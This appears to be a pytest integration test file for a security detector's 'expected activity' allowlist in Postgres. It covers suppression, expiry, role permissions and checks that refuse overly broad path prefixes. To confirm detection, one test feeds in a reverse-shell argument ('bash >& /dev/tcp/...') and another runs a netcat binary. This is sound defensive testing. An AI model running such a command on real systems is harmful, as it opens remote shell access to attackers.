"""Expected activity against a migrated Postgres, from the API to the detector.

Marked ``integration``; see test_node_alerts_pg for how it finds the database.
The API side connects as ``sentinel_app``, the detector as the owner.
"""

import json
import os
import sys
import uuid
from datetime import datetime, timedelta, timezone

import fakeredis
import pytest

_BACKEND = os.path.join(os.path.dirname(__file__), "..")
for _dir in (os.path.dirname(__file__), os.path.join(_BACKEND, "ai-engine")):
    sys.path.insert(0, _dir)

import test_node_alerts_pg as alerts_pg  # noqa: E402

pytestmark = pytest.mark.integration


@pytest.fixture
def node(node_with_tables):
    cur, host = node_with_tables
    yield cur, host
    cur.execute("DELETE FROM node_expected WHERE created_by = %s", (host,))


node_with_tables = alerts_pg.node


@pytest.fixture
def detect(node):
    """Runs events through the real consumer; returns the summaries raised."""
    import psycopg2
    from node_consumer import NodeConsumer
    from node_scoring import RuleScorer

    cur, host = node
    conn = psycopg2.connect(alerts_pg.OWNER_URL)
    client = fakeredis.FakeRedis(decode_responses=True)
    consumer = NodeConsumer(client, RuleScorer(), stream="s", group="g")
    consumer.ensure_group()

    def run(path, uid=54321, args=None, ago=0):
        at = datetime.now(timezone.utc) - timedelta(seconds=ago)
        event = {
            "event_type": "execve",
            "timestamp": at.isoformat(),
            "pid": 5,
            "uid": uid,
            "comm": path.rsplit("/", 1)[-1],
            "exe": path,
            "args": args or [path],
            "hostname": host,
        }
        client.xadd("s", {"event": json.dumps(event)})
        written = consumer.process_once(conn, block_ms=1)
        assert client.xpending("s", "g")["pending"] == 0
        return written

    run.conn = conn
    yield run
    conn.close()


def test_from_adding_to_ending(node, detect):
    import expected_store

    cur, host = node
    name = uuid.uuid4().hex[:8]
    program = f"/tmp/{name}/job/run"
    assert detect(program) == 1

    entry = expected_store.validate(
        {"path": f"/tmp/{name}/", "uid": 54321, "reason": "nightly", "days": 30}
    )
    entry_id = expected_store.add(**entry, created_by=host)
    assert detect(program) == 0
    assert detect(program, uid=54322) == 1
    assert detect(program, ago=3600) == 1  # it happened before the entry
    assert detect(program, args=["run", "bash >& /dev/tcp/192.0.2.1/9"]) == 1

    (shown,) = [e for e in expected_store.list_entries() if e["id"] == entry_id]
    assert (shown["path"], shown["reason"]) == (f"/tmp/{name}/", "nightly")
    assert shown["times_used"] == 1 and shown["last_used_at"]

    assert expected_store.end(entry_id, host)
    assert not expected_store.end(entry_id, host)
    assert detect(program) == 1  # at once
    assert entry_id not in [e["id"] for e in expected_store.list_entries()]


def _add(cur, host):
    cur.execute(
        "INSERT INTO node_expected (path_prefix, uid, reason, created_by, ends_at) "
        "VALUES ('/tmp/build/', 54321, 'r', %s, now() + interval '9 days') "
        "RETURNING id",
        (host,),
    )
    return cur.fetchone()[0]


def test_a_row_held_by_the_api_role_does_not_hold_up_detection(node, detect):
    import psycopg2

    cur, host = node
    entry_id = _add(cur, host)
    held = psycopg2.connect(alerts_pg.APP_URL)
    with held.cursor() as other:
        other.execute(
            "UPDATE node_expected SET ended_by = ended_by WHERE id = %s", (entry_id,)
        )
        with detect.conn.cursor() as mine:
            mine.execute("SET statement_timeout = '3s'")
        detect.conn.commit()
        assert detect("/tmp/build/run") == 0
        assert detect("/tmp/build/nc") == 1
    held.rollback()
    held.close()


def test_without_the_table_detection_goes_on(node, detect):
    cur, host = node
    _add(cur, host)
    cur.execute("ALTER TABLE node_expected RENAME TO node_expected_away")
    try:
        assert detect("/tmp/build/run") == 1
    finally:
        cur.execute("ALTER TABLE node_expected_away RENAME TO node_expected")
    assert detect("/tmp/build/run") == 0


def test_what_ended_cannot_be_brought_back(node):
    import psycopg2

    cur, host = node
    entry_id = _add(cur, host)
    cur.execute(
        "UPDATE node_expected SET ended_by = 'ana', ends_at = now() WHERE id = %s",
        (entry_id,),
    )
    for change in (
        "ends_at = now() + interval '1 day'",
        "ended_by = NULL",
        "ended_by = 'bob'",
    ):
        with pytest.raises(psycopg2.errors.CheckViolation):
            cur.execute(f"UPDATE node_expected SET {change} WHERE id = %s", (entry_id,))
    cur.execute(
        "UPDATE node_expected SET times_used = 5 WHERE id = %s", (entry_id,)
    )  # events from before are still counted


@pytest.mark.parametrize(
    "statement",
    [
        "UPDATE node_expected SET path_prefix = '/tmp/other/'",
        "UPDATE node_expected SET uid = 0",
        "UPDATE node_expected SET created_by = 'someone'",
        "UPDATE node_expected SET times_used = 0",
        "DELETE FROM node_expected",
        "INSERT INTO node_expected (path_prefix, uid, reason, created_by, ends_at, "
        "created_at) VALUES ('/tmp/abc/', 1, 'r', 'c', now(), now() - interval '9 d')",
    ],
)
def test_the_app_role_cannot_rewrite_what_was_expected(node, statement):
    import psycopg2

    if alerts_pg.APP_URL == alerts_pg.OWNER_URL:
        pytest.skip("AUDIT_TEST_DATABASE_URL does not name the app role")
    conn = psycopg2.connect(alerts_pg.APP_URL)
    with pytest.raises(psycopg2.errors.InsufficientPrivilege), conn.cursor() as cur:
        cur.execute(statement)
    conn.close()


@pytest.mark.parametrize(
    "path, days, allowed",
    [
        ("/tmp/ci/", 30, True),
        ("/var/tmp/pip-", 366, True),
        ("/tmp/", 30, False),
        ("/tmp/ab", 30, False),
        ("/tmp//build/", 30, False),
        ("/tmp/build/../", 30, False),
        ("/tmp/build/..", 30, False),
        ("/usr/bin/", 30, False),
        ("/home/tmp/build/", 30, False),
        ("/tmp/build/", 400, False),
    ],
)
def test_the_table_itself_refuses_what_is_too_broad(node, path, days, allowed):
    import psycopg2

    cur, host = node
    values = (path, host, days)
    statement = (
        "INSERT INTO node_expected (path_prefix, uid, reason, created_by, ends_at) "
        "VALUES (%s, 1, 'r', %s, now() + make_interval(days => %s))"
    )
    if allowed:
        cur.execute(statement, values)
    else:
        with pytest.raises(psycopg2.errors.CheckViolation):
            cur.execute(statement, values)
